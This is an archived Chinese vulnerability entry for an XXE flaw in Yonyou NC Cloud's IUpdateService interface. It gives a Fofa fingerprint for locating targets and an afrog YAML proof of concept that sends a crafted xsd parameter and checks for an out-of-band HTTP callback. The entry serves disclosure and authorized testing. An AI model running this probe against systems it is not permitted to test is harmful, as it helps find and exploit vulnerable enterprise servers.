---
title: 'yonyou-nccloud-iupdateservice-xxe: 用友NC Cloud IUpdateService接口存在XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou nc cloud iupdate service
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-iupdateservice-xxe.yaml
biupoc_url: https://poc.biu.life/ti/WPepzfoWya8uzN19HlGH3poezFHd5yzXLifgI1RZqcxr3LK7szLjbwXwwMcT2B6M8I54nbFspKlxHpCYnoCGuVf-UberhYfk48HD3kr5ndy_V8OX7pHiQjQ65cXHh7cGmXb2Ad_A
references:
- https://www.cnblogs.com/pa0fu/p/18269348
- https://cn-sec.com/archives/2387999.html
- https://avd.aliyun.com/detail?id=AVD-2022-1395691
- https://security.zone.ci/aliyun/ali_nonvd/243456.html
- https://zone.huoxian.cn/d/201-ncxxe
- https://cn-sec.com/archives/2280072.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.ddpoc.com/DVB-2024-6202.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-218-1-1.html
---

# yonyou-nccloud-iupdateservice-xxe: 用友NC Cloud IUpdateService接口存在XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WPepzfoWya8uzN19HlGH3poezFHd5yzXLifgI1RZqcxr3LK7szLjbwXwwMcT2B6M8I54nbFspKlxHpCYnoCGuVf-UberhYfk48HD3kr5ndy_V8OX7pHiQjQ65cXHh7cGmXb2Ad_A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou nc cloud iupdate service
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

NC Cloud是用友推出的大型企业数字化平台。 用友网络科技股份有限公司NC Cloud存在任意文件上传漏洞，攻击者可利用该漏洞获取服务器控制权。该系统IUpdateService接口存在实体注入漏洞Fofa: icon_hash="1085941792"

## PoC

```yaml
id: yonyou-nccloud-iupdateservice-xxe

info:
  name: 用友NC Cloud IUpdateService接口存在XXE漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    NC Cloud是用友推出的大型企业数字化平台。 用友网络科技股份有限公司NC Cloud存在任意文件上传漏洞，攻击者可利用该漏洞获取服务器控制权。该系统IUpdateService接口存在实体注入漏洞
    Fofa: icon_hash="1085941792"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzIxMjEzMDkyMA==&mid=2247485049&idx=1&sn=7a625025a84db9cf45edd31992458c41&chksm=974b8b7ea03c02685c2983a4cb6db054213f3e87a49268b1c7268f6d684792f91d88ca0cd5f2&scene=21#wechat_redirect
  tags: yonyou,nccloud,xxe
  created: 2024/01/16

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: GET
      path: /uapws/service/nc.uap.oba.update.IUpdateService?xsd={{oobHTTP}}
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nccloud-iupdateservice-xxe-用友nc-cloud-iupdateservice接口存在xxe漏洞.yaml`](../../pocs/2025/2025_yonyou-nccloud-iupdateservice-xxe-用友nc-cloud-iupdateservice接口存在xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-iupdateservice-xxe.yaml
- https://www.cnblogs.com/pa0fu/p/18269348
- https://cn-sec.com/archives/2387999.html
- https://avd.aliyun.com/detail?id=AVD-2022-1395691
- https://security.zone.ci/aliyun/ali_nonvd/243456.html
- https://zone.huoxian.cn/d/201-ncxxe
- https://cn-sec.com/archives/2280072.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.ddpoc.com/DVB-2024-6202.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-218-1-1.html
